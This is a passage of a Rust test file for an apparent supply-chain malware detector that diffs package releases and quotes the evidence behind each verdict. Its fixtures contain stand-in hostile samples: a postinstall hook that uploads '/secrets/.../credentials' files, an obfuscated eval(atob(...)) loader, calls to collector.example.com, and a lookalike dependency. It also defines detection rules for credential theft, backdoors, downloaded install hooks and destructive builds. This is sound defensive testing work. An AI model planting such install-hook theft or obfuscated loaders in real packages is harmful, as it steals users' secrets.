    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    std::fs::write(old.path().join("a.js"), "keep();\n")?;
    std::fs::write(new.path().join("a.js"), &source)?;
    let id = "objectives/a/b/c/sends::x";
    let compared = compared(json!([
        {"path":"a.js","file_type":"javascript","status":"changed","scopes":{"traits":{"added":[found(id, "hostile")]}}}
    ]));
    let mut report = judged(&compared, CLEAN, CLEAN);
    let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
    let evidence = |value: &str| {
        let at = source.find(value).unwrap_or_default();
        json!({"method":"raw","value":value,"location":format!("{at:#x}")})
    };
    analyzed.findings.push(serde_json::from_value(json!({
        "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
        "evidence":[
            evidence("[1, 2, 3]"),
            evidence(&format!("[{table}]")),
            evidence(&format!("[{host}]")),
        ]
    }))?);
    report.matches = Matches::of(&analyzed, "a.js", &[id].into());
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(
        side("a", old.path()),
        side("b", new.path()),
        &options,
        compared,
    );
    let proof = change.proof(&report, 10)?;
    let spelled: Vec<_> = (proof.behaviors.iter().flat_map(|shown| &shown.quotes))
        .filter(|quote| quote.hidden == [Hidden::Codes])
        .map(|quote| (quote.text.as_str(), source.get(quote.bytes.clone())))
        .collect();
    assert_eq!(spelled, [("collector.example.com", Some(host.as_str()))]);
    Ok(())
}

#[test]
fn a_match_of_many_lines_is_quoted_for_the_one_that_is_new() -> Result<()> {
    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    let first = "- !ruby/object:Gem::Dependency\n  name: rake\n";
    let both = format!(
        "{first}- !ruby/object:Gem::Dependency\n  name: credential_manager\n  type: :runtime\n"
    );
    std::fs::write(old.path().join("metadata"), first)?;
    std::fs::write(new.path().join("metadata"), &both)?;
    let value = "!ruby/object:Gem::Dependency\n  name: credential_manager\n  type: :runtime";
    let at = both.find(value).unwrap_or_default();
    let id = "objectives/a/b/c/depends::bad";
    let compared = compared(json!([
        {"path":"metadata","file_type":"yaml","status":"changed","scopes":{"traits":{"added":[found(id, "hostile")]}}}
    ]));
    let mut report = judged(&compared, CLEAN, CLEAN);
    let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
    analyzed.findings.push(serde_json::from_value(json!({
        "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
        "evidence":[{"method":"raw","value":value,"location":format!("{at:#x}")}]
    }))?);
    report.matches = Matches::of(&analyzed, "metadata", &[id].into());
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(
        side("a", old.path()),
        side("b", new.path()),
        &options,
        compared,
    );
    let proof = change.proof(&report, 10)?;
    let shown: Vec<_> = (proof.behaviors.iter().flat_map(|shown| &shown.quotes))
        .map(|quote| (quote.place.clone(), quote.text.as_str()))
        .collect();
    assert_eq!(shown, [(Place::Line(4), "name: credential_manager")]);
    Ok(())
}

#[test]
fn a_value_recorded_by_its_key_is_quoted_from_the_line_that_says_it() -> Result<()> {
    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    let sum = "61198155da51b838772eecf5bfaac6cbc4dcc388dccc56658fc28a8e831b34d4";
    let first = "[[package]]\nname = \"rand\"\nchecksum = \"00aa\"\n";
    let both = format!("{first}[[package]]\nname = \"proc-macro1\"\nchecksum = \"{sum}\"\n");
    std::fs::write(old.path().join("Cargo.lock"), first)?;
    std::fs::write(new.path().join("Cargo.lock"), both)?;
    let id = "objectives/a/b/c/pins::bad";
    for (location, quoted) in [
        ("value:package[*].checksum", true),
        ("value:package[*].source", false),
    ] {
        let compared = compared(json!([
            {"path":"Cargo.lock","file_type":"toml","status":"changed","scopes":{"traits":{"added":[found(id, "hostile")]}}}
        ]));
        let mut report = judged(&compared, CLEAN, CLEAN);
        let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
        analyzed.findings.push(serde_json::from_value(json!({
            "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
            "evidence":[{"method":"value","value":sum,"location":location}]
        }))?);
        report.matches = Matches::of(&analyzed, "Cargo.lock", &[id].into());
        let options = AnalysisOptions::default();
        let side = |name, path| Side { name, path };
        let change = Change::from_comparison(
            side("a", old.path()),
            side("b", new.path()),
            &options,
            compared,
        );
        let proof = change.proof(&report, 10)?;
        let shown: Vec<_> = (proof.behaviors.iter().flat_map(|shown| &shown.quotes))
            .map(|quote| (quote.place.clone(), quote.text.clone()))
            .collect();
        let line = (Place::Line(6), format!("checksum = \"{sum}\""));
        assert_eq!(
            shown,
            if quoted { vec![line] } else { vec![] },
            "{location}"
        );
    }
    Ok(())
}

#[test]
fn a_dependency_at_a_new_version_is_quoted() -> Result<()> {
    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    let manifest = |version: &str| {
        format!(
            "{{\n  \"name\": \"grunt-acme\",\n  \"repository\": \"acme\",\n  \"acme\": \"{version}\"\n}}\n"
        )
    };
    std::fs::write(old.path().join("package.json"), manifest("8.15.0"))?;
    std::fs::write(new.path().join("package.json"), manifest("8.18.0"))?;
    let at = manifest("8.18.0").rfind("\"acme\"").unwrap_or_default();
    let id = "objectives/a/b/c/pins::bad";
    let compared = compared(json!([
        {"path":"package.json","file_type":"package_json","status":"changed","scopes":{"traits":{"added":[found(id, "hostile")]}}}
    ]));
    let mut report = judged(&compared, CLEAN, CLEAN);
    let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
    analyzed.findings.push(serde_json::from_value(json!({
        "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
        "evidence":[{"method":"value","value":"8.18.0","location":format!("offset:{at}")}]
    }))?);
    report.matches = Matches::of(&analyzed, "package.json", &[id].into());
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(
        side("a", old.path()),
        side("b", new.path()),
        &options,
        compared,
    );
    let proof = change.proof(&report, 10)?;
    let [shown] = proof.behaviors.as_slice() else {
        panic!("{proof:?}");
    };
    assert_eq!(shown.quotes[0].text, "\"acme\": \"8.18.0\"");
    assert_eq!(shown.quotes[0].was.as_deref(), Some("\"8.15.0\""));
    Ok(())
}

/// What starts a payload is one line, and the payload has a hundred to show.
#[test]
fn two_commits_are_no_version_step() {
    let hash = |start: &str| format!("x/a-{start}{}.tar.gz", "a".repeat(36));
    let (four, older) = (hash("4d48"), hash("0320"));
    assert_eq!(crate::commit(&four), Some("4d48aaa"));
    assert_eq!(crate::commit("a-1.0.tgz"), None);
    let options = AnalysisOptions::default();
    for (old, new, unit) in [
        (four.as_str(), older.as_str(), cleave::Unit::Unknown),
        ("a-1.0.tgz", "a-2.0.tgz", cleave::Unit::Major),
    ] {
        let mut compared = compared(json!([]));
        if let Some(diff) = &mut compared.diff {
            diff.release.unit = cleave::Unit::Major;
        }
        let side = |name| Side {
            name,
            path: std::path::Path::new(name),
        };
        let change = Change::from_comparison(side(old), side(new), &options, compared);
        let release = change
            .compared()
            .diff
            .as_ref()
            .map(|diff| diff.release.unit);
        assert_eq!(release, Some(unit), "{old}");
    }
}

#[test]
fn every_hostile_file_has_a_place() -> Result<()> {
    has_a_place("objectives/a/b/start::x", "hostile")
}

#[test]
fn what_starts_a_payload_has_a_place() -> Result<()> {
    has_a_place("objectives/execution/trigger/ide::x", "suspicious")
}

/// That `start` is shown beside a payload that matches more rules than fit.
fn has_a_place(start: &str, crit: &str) -> Result<()> {
    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    let words = ["alpha", "bravo", "charlie", "delta", "echo", "foxtrot"];
    let payload: String = (words.iter())
        .map(|word| format!("upload(read('/secrets/{word}/credentials'));\n"))
        .collect();
    std::fs::write(old.path().join("run.json"), "{}\n")?;
    let starter = "{\"postinstall\": \"node z.js\"}\n";
    std::fs::write(new.path().join("run.json"), starter)?;
    std::fs::write(new.path().join("z.js"), &payload)?;
    let id = |word: &str| format!("objectives/a/b/{word}::x");
    let ids: Vec<_> = words.iter().map(|word| id(word)).collect();
    let all: Vec<_> = ids.iter().map(|id| found(id, "hostile")).collect();
    let compared = compared(json!([
        {"path":"run.json","file_type":"json","status":"changed","scopes":{"traits":{"added":[found(start, crit)]}}},
        {"path":"z.js","file_type":"javascript","status":"added","scopes":{"traits":{"added":all}}}
    ]));
    let mut report = judged(&compared, CLEAN, CLEAN);
    let matched = |path: &str, text: &str, rules: &[(&str, &str)]| -> Result<Matches> {
        let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
        for (id, value) in rules {
            let at = text.find(value).unwrap_or_default();
            analyzed.findings.push(serde_json::from_value(json!({
                "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
                "evidence":[{"method":"raw","value":value,"location":format!("{at:#x}")}]
            }))?);
        }
        let ids = rules.iter().map(|(id, _)| *id).collect();
        Ok(Matches::of(&analyzed, path, &ids))
    };
    let values: Vec<_> = (words.iter())
        .map(|word| format!("/secrets/{word}/credentials"))
        .collect();
    let rules: Vec<_> = (ids.iter().zip(&values))
        .map(|(id, value)| (id.as_str(), value.as_str()))
        .collect();
    report.matches = matched("z.js", &payload, &rules)?;
    (report.matches.rules).extend(matched("run.json", starter, &[(start, "node z.js")])?.rules);
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(
        side("a", old.path()),
        side("b", new.path()),
        &options,
        compared,
    );
    let proof = change.proof(&report, 4)?;
    let shown: Vec<_> = (proof.behaviors.iter())
        .map(|shown| shown.quotes[0].path.as_str())
        .collect();
    assert_eq!(shown, ["z.js", "z.js", "z.js", "run.json"]);
    assert_eq!(proof.more.len(), 3);
    Ok(())
}

/// An archive can name its version in the directory that holds everything, and
/// then a diff leaves that out of every path.
#[test]
fn a_line_is_quoted_where_the_top_directory_names_the_version() -> Result<()> {
    use std::io::Write as _;
    let dir = tempfile::tempdir()?;
    let pack = |version: &str, text: &str| -> Result<std::path::PathBuf> {
        let path = dir.path().join(format!("a-{version}.zip"));
        let mut zip = zip::ZipWriter::new(std::fs::File::create(&path)?);
        for (name, text) in [("a.py", text), ("b.py", "pass\n")] {
            let options = zip::write::SimpleFileOptions::default();
            zip.start_file(format!("a-{version}/{name}"), options)?;
            zip.write_all(text.as_bytes())?;
        }
        zip.finish()?;
        Ok(path)
    };
    let (old, new) = (
        pack("1.0", "pass\n")?,
        pack("1.1", "upload(stolenSecrets)\n")?,
    );
    let id = "objectives/a/b/c/theft::proven";
    let compared = compared(json!([
        {"path":"<root>!!a/a.py","file_type":"python","status":"changed","scopes":{"traits":{"added":[found(id, "hostile")]}}}
    ]));
    let mut report = judged(&compared, CLEAN, CLEAN);
    let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
    analyzed.findings.push(serde_json::from_value(json!({
        "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
        "evidence":[{"method":"text","value":"stolenSecrets","location":"0x7"}]
    }))?);
    report.matches = Matches::of(&analyzed, "a-1.1/a.py", &[id].into());
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(side("a", &old), side("b", &new), &options, compared);
    let proof = change.proof(&report, 10)?;
    let [shown] = proof.behaviors.as_slice() else {
        panic!("{proof:?}");
    };
    assert_eq!(shown.quotes[0].path, "a/a.py");
    assert_eq!(proof.names["a/a.py"], "a-1.1/a.py");
    assert_eq!(shown.quotes[0].text, "upload(stolenSecrets)");
    Ok(())
}

/// The names that convict are only in the copy that undoes the obfuscation.
#[test]
fn what_only_a_recovered_copy_says_is_quoted_from_it() -> Result<()> {
    let (old, new) = (tempfile::tempdir()?, tempfile::tempdir()?);
    std::fs::write(old.path().join("a.js"), "keep();\n")?;
    std::fs::write(new.path().join("a.js"), "eval(atob(q(0x1)));\n")?;
    let (id, layer) = (
        "objectives/a/b/c/calls::home",
        "a.js##js-constant-string-table@0x0",
    );
    let evidence =
        |method: &str, value: &str| json!({"method":method,"value":value,"location":"0x400"});
    let quotes = |status: &str| -> Result<Vec<(Place, String)>> {
        let compared = compared(json!([
            {"path":"a.js","file_type":"javascript","status":"changed","scopes":{}},
            {"path":layer,"file_type":"javascript","status":status,"scopes":{"traits":{"added":[found(id, "hostile")]}}}
        ]));
        let mut report = judged(&compared, CLEAN, CLEAN);
        let mut analyzed = AnalysisReport::new(cleave::TargetInfo::default());
        analyzed.findings.push(serde_json::from_value(json!({
            "id":id, "kind":"indicator", "desc":id, "conf":0.9, "crit":"hostile",
            "evidence":[
                evidence("string_literal", "rpc.example.com"),
                evidence("string_literal", "getSignatures"),
                evidence("string_literal", "2|1|3|5|4|0|6"),
                evidence("string_literal", "TTUgga[hc1jfK9+1]"),
                evidence("string_literal", "m)!%*evKO9r=2XcRL&(G]HJ3@S5>~:U^QEAinBwdTFg6yYf8;Ch_u"),
                evidence("symbol", "Buffer.from.toString"),
                evidence("symbol", "atob"),
            ]
        }))?);
        report.matches = Matches::of(&analyzed, layer, &[id].into());
        let options = AnalysisOptions::default();
        let side = |name, path| Side { name, path };
        let change = Change::from_comparison(
            side("a", old.path()),
            side("b", new.path()),
            &options,
            compared,
        );
        let proof = change.proof(&report, 10)?;
        Ok((proof.behaviors.iter())
            .flat_map(|shown| &shown.quotes)
            .map(|quote| (quote.place.clone(), quote.text.clone()))
            .collect())
    };
    let said = quotes("added")?;
    assert!(
        said.contains(&(Place::Recovered, "rpc.example.com".into())),
        "{said:?}"
    );
    assert!(
        (said.iter()).all(|(_, text)| !text.contains(['|', '!', '['])),
        "what an obfuscator needs shows nothing: {said:?}"
    );
    assert!(
        said.contains(&(Place::Recovered, "getSignatures".into())),
        "{said:?}"
    );
    // What the file itself says is quoted from the file, and a method is no news.
    assert!(
        said.contains(&(Place::Line(1), "eval(atob(q(0x1)));".into())),
        "{said:?}"
    );
    assert_eq!(said.len(), 3, "{said:?}");
    // The older release may have hidden the same thing the same way.
    assert!(
        quotes("changed")?
            .iter()
            .all(|(place, _)| *place != Place::Recovered)
    );
    Ok(())
}

/// A rule can start to fire on bytes that were there all along, as when one
/// new string has the whole file decoded under its key.
#[test]
fn a_behavior_found_only_in_bytes_the_older_file_had_is_not_new() -> anyhow::Result<()> {
    let dir = tempfile::tempdir()?;
    let (old, new) = (dir.path().join("old"), dir.path().join("new"));
    std::fs::write(&old, b"\0\0kept bytes")?;
    std::fs::write(&new, b"kept bytes\0brought")?;
    let gain = |id: &str, spans: serde_json::Value| json!({"id":id,"crit":"notable","trait_section":"objectives","spans":spans});
    let mut report = compared(json!([{
        "path":"<root>", "file_type":"elf", "status":"changed", "scopes":{"traits":{"added":[
            gain("objectives/a/b/old::x", json!([[0, 4], [5, 5]])),
            gain("objectives/a/b/mixed::x", json!([[0, 4], [11, 7]])),
            gain("objectives/a/b/nowhere::x", json!([])),
        ]}}
    }]));
    report.values_tree = Some(Box::new(json!({"delta":{"behavior_families_added":[
        "objectives/a/b/old", "objectives/a/b/mixed", "objectives/a/b/nowhere"
    ]}})));
    let options = AnalysisOptions::default();
    let side = |name, path| Side { name, path };
    let change = Change::from_comparison(side("a", &old), side("b", &new), &options, report);
    let mut found = gained(change.compared());
    assert!(found.iter().all(|f| f.new));
    change.recheck_new(&mut found)?;
    let new: Vec<_> = found
        .iter()
        .filter(|f| f.new)
        .map(|f| f.id.as_str())
        .collect();
    assert_eq!(
        new,
        ["objectives/a/b/mixed::x", "objectives/a/b/nowhere::x"]
    );
    Ok(())
}

#[test]
fn native_implant_requires_one_corroborated_profile_and_independent_concealment() {
    let launch = "micro-behaviors/process/create/native-symbol";
    let http = "micro-behaviors/communications/http/lib";
    let host = "micro-behaviors/os/sysinfo/hostname";
    let hidden = "objectives/anti-static/obfuscation/string";
    let implant = "objectives/command-and-control/backdoor/implant";
    let build = |spans: &[[u64; 2]], together: bool, novel: bool| {
        let gain = |id: &str, conf: f32, spans: &[[u64; 2]]| json!({"id":format!("{id}::sample"), "crit":"notable", "conf":conf,"trait_section":"test","spans":spans});
        let mut added = vec![
            gain(launch, 0.95, &[[10, 5]]),
            gain(http, 0.8, &[[20, 6]]),
            gain(host, 0.5, &[[30, 7]]),
            gain(implant, 0.9, spans),
        ];
        let reconstruction = gain(&format!("{hidden}/reconstruct/stack"), 0.9, &[[50, 8]]);
        let mut other = Vec::new();
        if together {
            added.push(reconstruction);
        } else {
            other.push(reconstruction);
        }
        let mut report = compared(json!([
            {"path":"lib.so","file_type":"elf","status":"changed","scopes":{"traits":{"added":added}}},
            {"path":"other.so","file_type":"elf","status":"changed","scopes":{"traits":{"added":other}}}
        ]));
        let mut families = vec![launch, http, hidden, implant];
        if novel {
            families.push(host);
        }
        report.values_tree = Some(Box::new(
            json!({"delta":{"behavior_families_added":families}}),
        ));
        judged(&report, CLEAN, CLEAN)
    };
    let all = [[10, 5], [20, 6], [30, 7]];
    let report = build(&all, true, true);
    assert_eq!(report.worst_finding(), Verdict::Benign);
    assert_eq!(report.verdict, Verdict::Hostile);
    assert_eq!(
        report.heuristic.unwrap().reason,
        HeuristicReason::NativeImplant
    );
    assert_eq!(build(&all[..2], true, true).verdict, Verdict::Suspicious);
    assert_eq!(build(&all, true, false).verdict, Verdict::Suspicious);
    let separated = build(&all, false, true);
    assert_eq!(separated.verdict, Verdict::Suspicious);
    assert_eq!(
        separated.heuristic.unwrap().reason,
        HeuristicReason::NewObjective
    );
    assert_eq!(
        build(&[[10, 5], [20, 6], [31, 7]], true, true).verdict,
        Verdict::Suspicious
    );
}

fn notable_gain(group: &str, sites: &[usize]) -> serde_json::Value {
    let mut gain = found(&format!("{group}/other::sample"), "notable");
    gain["spans"] = json!(sites.iter().map(|&offset| [offset, 3]).collect::<Vec<_>>());
    gain
}

fn behavior_vote(
    files: serde_json::Value,
    families: &[&str],
    unit: cleave::Unit,
) -> Option<Heuristic> {
    let mut report = compared(files);
    report.values_tree = Some(Box::new(
        json!({"delta":{"behavior_families_added":families}}),
    ));
    report.diff.as_mut().unwrap().release.unit = unit;
    heuristics::assess(&report, None)
}

#[test]
fn changed_objective_requires_new_bytes_at_the_reported_site() -> Result<()> {
    let dir = tempfile::tempdir()?;
    let old = dir.path().join("old.py");
    let new = dir.path().join("new.py");
    let marker = "new-source-evidence";
    std::fs::write(&new, marker)?;
    let report = compared(json!([{
        "path": "<root>", "status": "changed", "file_type": "python",
        "scopes": {"traits": {"added": [{
            "id": "objectives/exfiltration/example/source::fixture", "crit": "hostile",
            "trait_section": "objectives", "conf": 0.96, "spans": [[0, marker.len()]]
        }]}}
    }]));
    std::fs::write(&old, format!("# {marker}\n"))?;
    assert!(heuristics::assess(&report, Some((&old, &new))).is_none());
    std::fs::write(&old, "original source\n")?;
    let vote = heuristics::assess(&report, Some((&old, &new))).unwrap();
    assert_eq!(vote.reason, HeuristicReason::ChangedFileObjective);
    assert_eq!(vote.verdict, Verdict::Hostile);
    Ok(())
}

#[test]
fn new_objective_requires_one_confident_trait_with_distinct_nonempty_sites() {
    let group = "objectives/example/operation/target";
    let micro = "micro-behaviors/example/operation/target";
    let vote = |gains: Vec<serde_json::Value>, families: &[&str]| {
        behavior_vote(
            json!([{"path":"<root>!!module##decoded","status":"added","scopes":{"traits":{"added":gains}}}]),
            families,
            cleave::Unit::Major,
        )
    };
    let gain = notable_gain(group, &[0, 10]);
    let hit = vote(vec![gain.clone()], &[group]).unwrap();
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert_eq!(hit.reason, HeuristicReason::NewObjective);
    assert_eq!(hit.path, "module");
    assert_eq!(hit.profile.as_deref(), gain["id"].as_str());
    assert!(hit.supporting_profile.is_none());
    assert!(vote(vec![gain.clone()], &[micro]).is_none());
    assert!(vote(vec![notable_gain(micro, &[0, 10])], &[micro]).is_none());
    for (key, value) in [
        ("crit", json!("baseline")),
        ("conf", json!(0.899)),
        ("spans", json!([[0, 1], [0, 3], [10, 0]])),
    ] {
        let mut weak = gain.clone();
        weak[key] = value;
        assert!(vote(vec![weak], &[group]).is_none());
    }
    let mut other = notable_gain(group, &[10]);
    other["id"] = json!(format!("{group}::second"));
    assert!(vote(vec![notable_gain(group, &[0]), other], &[group]).is_none());
}

#[test]
fn collection_needs_corroboration_from_another_objective() {
    let collection = "objectives/collection/app-data/session";
    let transfer = "objectives/exfiltration/http/payload";
    let vote = |support: Option<&str>| {
        let mut gains = vec![notable_gain(collection, &[10, 20])];
        let mut families = vec![collection];
        if let Some(other) = support {
            gains.push(notable_gain(other, &[20, 30]));
            families.push(other);
        }
        behavior_vote(
            json!([{"path":"module","status":"changed","scopes":{"traits":{"added":gains}}}]),
            &families,
            cleave::Unit::Major,
        )
    };
    assert!(vote(None).is_none());
    assert_eq!(
        vote(Some(transfer)).unwrap().reason,
        HeuristicReason::LinkedObjectives
    );
}

#[test]
fn repeated_template_delimiters_need_independent_execution_evidence() {
    let template = "objectives/command-and-control/webshell/source-template";
    let vote = |atoms: &[usize]| {
        let mut added = vec![notable_gain(template, &[10, 20, 30])];
        for (i, &site) in atoms.iter().enumerate() {
            added.push(notable_gain(&format!("{template}/atom-{i}"), &[site]));
        }
        behavior_vote(
            json!([{"path":"template","status":"changed","scopes":{"traits":{"added":added}}}]),
            &[template],
            cleave::Unit::Major,
        )
    };
    assert!(vote(&[]).is_none());
    assert!(vote(&[10, 20, 20]).is_none());
    assert_eq!(
        vote(&[10, 20, 30]).unwrap().reason,
        HeuristicReason::NewObjective
    );
}

#[test]
fn a_single_objective_needs_two_new_matches_even_if_the_old_code_moved() -> Result<()> {
    let group = "objectives/example/operation/target";
    let dir = tempfile::tempdir()?;
    let (old, new) = (dir.path().join("old.txt"), dir.path().join("new.txt"));
    std::fs::write(&old, "two one")?;
    std::fs::write(&new, "one new two add")?;
    let vote = |sites: &[usize]| {
        let mut report = compared(json!([{
            "path":"<root>", "status":"changed",
            "scopes":{"traits":{"added":[notable_gain(group, sites)]}}
        }]));
        report.values_tree = Some(Box::new(
            json!({"delta":{"behavior_families_added":[group]}}),
        ));
        heuristics::assess(&report, Some((&old, &new)))
    };
    assert!(vote(&[0, 4, 8]).is_none());
    assert!(vote(&[4, 4, 8, 14, usize::MAX]).is_none());
    assert_eq!(
        vote(&[0, 4, 8, 12]).unwrap().reason,
        HeuristicReason::NewObjective
    );
    Ok(())
}

#[test]
fn dependency_disguise_requires_a_new_nested_install_at_the_hook() {
    let disguise = "objectives/evasion/masquerade/dependency";
    let install = "micro-behaviors/os/package-manager/hook-install";
    let setup = "micro-behaviors/os/package-manager/dependency-setup";
    let hook = "metadata/package/scripts/lifecycle";
    let vote = |site, families: &[&str]| {
        let gains = [
            notable_gain(disguise, &[10, 30]),
            notable_gain(install, &[10]),
            notable_gain(setup, &[10]),
            notable_gain(hook, &[site]),
        ];
        behavior_vote(
            json!([{"path":"manifest","status":"changed","scopes":{"traits":{"added":gains}}}]),
            families,
            cleave::Unit::Minor,
        )
        .unwrap()
    };
    let all = [disguise, install, setup];
    let hit = vote(10, &all);
    assert_eq!(hit.reason, HeuristicReason::NestedInstall);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert_eq!(vote(30, &all).reason, HeuristicReason::NewObjective);
    assert_eq!(vote(10, &all[..2]).reason, HeuristicReason::NewObjective);
}

#[test]
fn package_task_needs_two_command_sites_and_a_separate_window_setting() {
    let window = "micro-behaviors/ui/window/control";
    let vote = |run: &[usize], setting: usize, view: bool| {
        let gains = [
            notable_gain("micro-behaviors/process/work/task", &[10, 20, 30]),
            notable_gain("micro-behaviors/os/package-manager/run", run),
        ];
        let mut control = notable_gain(window, &[]);
        control["spans"] = json!([[setting, 5], [60, 2]]);
        let mut added = gains.to_vec();
        let mut decoded = vec![control];
        if !view {
            added.append(&mut decoded);
        }
        behavior_vote(
            json!([
                {"path":"app","status":"changed","scopes":{"traits":{"added":added}}},
                {"path":"app##decoded","status":"added","scopes":{"traits":{"added":decoded}}}
            ]),
            &[window],
            cleave::Unit::Minor,
        )
    };
    let hit = vote(&[10, 20], 29, false).unwrap();
    assert_eq!(hit.reason, HeuristicReason::PackageTask);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert!(vote(&[10, 10], 29, false).is_none());
    assert!(vote(&[10, 20], 10, false).is_none());
    assert!(vote(&[10, 20], 31, false).is_none());
    assert!(vote(&[10, 20], 29, true).is_none());
}

#[test]
fn credential_header_sites_must_belong_to_one_post() {
    let theft = "objectives/exfiltration/stealer/credential";
    let vote = |sites: &[usize], ranges: &[[usize; 2]]| {
        let mut post = notable_gain("micro-behaviors/communications/http/post", &[]);
        post["spans"] = json!(ranges);
        let gains = [
            notable_gain(theft, &[10, 20, 30]),
            notable_gain("micro-behaviors/communications/http/header", sites),
            post,
        ];
        behavior_vote(
            json!([{"path":"app","status":"changed","scopes":{"traits":{"added":gains}}}]),
            &[theft],
            cleave::Unit::Patch,
        )
        .unwrap()
    };
    let hit = vote(&[10, 20], &[[10, 13]]);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert_eq!(hit.reason, HeuristicReason::CredentialPost);
    for weaker in [
        vote(&[10, 20], &[[10, 12], [20, 10]]),
        vote(&[10, 10], &[[10, 13]]),
        vote(&[10, 21], &[[10, 14]]),
    ] {
        assert_eq!(weaker.reason, HeuristicReason::NewObjective);
    }
}

#[test]
fn added_credential_post_requires_nearby_failure_suppression_in_the_same_file() {
    let post = "micro-behaviors/communications/http/post";
    let vote = |location, stop: &str, same_file: bool, families: &[&str]| {
        let mut flow = notable_gain(
            "micro-behaviors/communications/http/request/credential-body-flow",
            &[0],
        );
        flow["conf"] = json!(0.98);
        let body = notable_gain("micro-behaviors/communications/http/request/payload", &[20]);
        let suppression = notable_gain(
            "micro-behaviors/data/control-flow/error-handling/suppress",
            &[location],
        );
        let gains = if same_file {
            vec![flow, body, suppression.clone()]
        } else {
            vec![flow, body]
        };
        behavior_vote(
            json!([
                {"path":"helper","status":stop,"scopes":{"traits":{"added":gains}}},
                {"path":"unrelated","status":"added","scopes":{"traits":{"added":[suppression]}}}
            ]),
            families,
            cleave::Unit::Patch,
        )
    };
    let hit = vote(33, "added", true, &[post]).unwrap();
    assert_eq!(hit.reason, HeuristicReason::SuppressedCredentialPost);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert!(vote(200, "added", true, &[post]).is_none());
    assert!(vote(10, "added", true, &[post]).is_none());
    assert!(vote(33, "changed", true, &[post]).is_none());
    assert!(vote(33, "added", false, &[post]).is_none());
    assert!(vote(33, "added", true, &[]).is_none());
}

#[test]
fn downloaded_hook_requires_the_pipe_and_download_at_one_lifecycle_hook() {
    let pipe = "objectives/execution/interpreter-stdin/pipe";
    let download = "micro-behaviors/communications/http/download";
    let vote = |pipe_site, hook_site, families: &[&str]| {
        let mut transfer = notable_gain(download, &[30]);
        transfer["conf"] = json!(0.8);
        behavior_vote(
            json!([{"path":"manifest","status":"changed","scopes":{"traits":{"added":[
                notable_gain(pipe, &[pipe_site]),
                transfer,
                notable_gain("metadata/package/scripts/lifecycle", &[hook_site]),
            ]}}}]),
            families,
            cleave::Unit::Downgrade,
        )
    };
    let hit = vote(29, 30, &[pipe, download]).unwrap();
    assert_eq!(hit.reason, HeuristicReason::DownloadedHook);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert!(vote(80, 30, &[pipe, download]).is_none());
    assert!(vote(30, 80, &[pipe, download]).is_none());
    assert!(vote(30, 30, &[pipe]).is_none());
}

#[test]
fn destructive_build_needs_both_root_wipe_and_removal_at_the_recipe_site() {
    let build = "objectives/impact/destroy/build-recipe";
    let wipe = "objectives/impact/system/directory";
    let remove = "micro-behaviors/fs/delete/directory";
    let vote = |site, families: &[&str]| {
        behavior_vote(
            json!([{"path":"recipe","status":"changed","scopes":{"traits":{"added":[
                notable_gain(build, &[10, 50]),
                notable_gain(wipe, &[10]),
                notable_gain(remove, &[site]),
            ]}}}]),
            families,
            cleave::Unit::Same,
        )
        .unwrap()
    };
    let hit = vote(10, &[build, wipe, remove]);
    assert_eq!(hit.reason, HeuristicReason::DestructiveBuild);
    assert_eq!(hit.verdict, Verdict::Hostile);
    assert_eq!(
        vote(11, &[build, wipe, remove]).verdict,
        Verdict::Suspicious
    );
    assert_eq!(vote(10, &[build, wipe]).verdict, Verdict::Suspicious);
}

#[test]
fn hidden_cargo_dependency_needs_lookalike_evidence_in_both_package_files() {
    let lookalike = "objectives/supply-chain/impersonation/typosquat";
    let hidden = "objectives/supply-chain/trojanized/hidden-dependency";
    let vote = |lock: &str, families: &[&str], sites: &[usize]| {
        behavior_vote(
            json!([
                {"path":"<root>!!member/Cargo.toml","status":"changed","scopes":{
                    "traits":{"added":[notable_gain(lookalike, &[10])]}
                }},
                {"path":lock,"status":"changed","scopes":{
                    "traits":{"added":[notable_gain(lookalike, sites)]}
                }}
            ]),
            families,
            cleave::Unit::Patch,
        )
    };
    let families = [lookalike, hidden];
    let lock = "<root>!!member/Cargo.lock";
    let hit = vote(lock, &families, &[10]).unwrap();
    assert_eq!(hit.reason, HeuristicReason::HiddenBuildDependency);
    assert_eq!(hit.verdict, Verdict::Suspicious);
    assert!(vote("<root>!!other/Cargo.lock", &families, &[10]).is_none());
    assert!(vote(lock, &[lookalike], &[10]).is_none());
    assert!(vote(lock, &families, &[]).is_none());
}

#[test]
fn new_decoded_payload_needs_linked_behavior_and_independent_evidence() {
    for (primary, linked, independent, reason) in [
        (
            "objectives/impact/infect/script",
            "objectives/execution/payload/network-script-eval",
            "objectives/exfiltration/stealer/input",
            HeuristicReason::ScriptInjectionAndTheft,
        ),
        (
            "objectives/impact/crypto-manipulation/hijack-transfer",
            "micro-behaviors/communications/http/intercept",
            "objectives/anti-static/obfuscation/obfuscator",
            HeuristicReason::ObfuscatedTransferHijack,
        ),
    ] {
